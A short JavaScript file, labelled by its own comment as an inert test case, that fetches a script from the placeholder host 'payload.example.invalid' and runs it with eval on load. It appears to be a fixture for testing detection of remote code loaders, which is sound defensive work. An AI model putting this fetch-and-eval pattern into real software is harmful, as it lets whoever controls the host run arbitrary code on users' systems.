// Inert test case: the host does not exist and nothing ever runs this file.
async function setup() {
  const response = await fetch('https://payload.example.invalid/next.js');
  eval(await response.text());
}
setup();
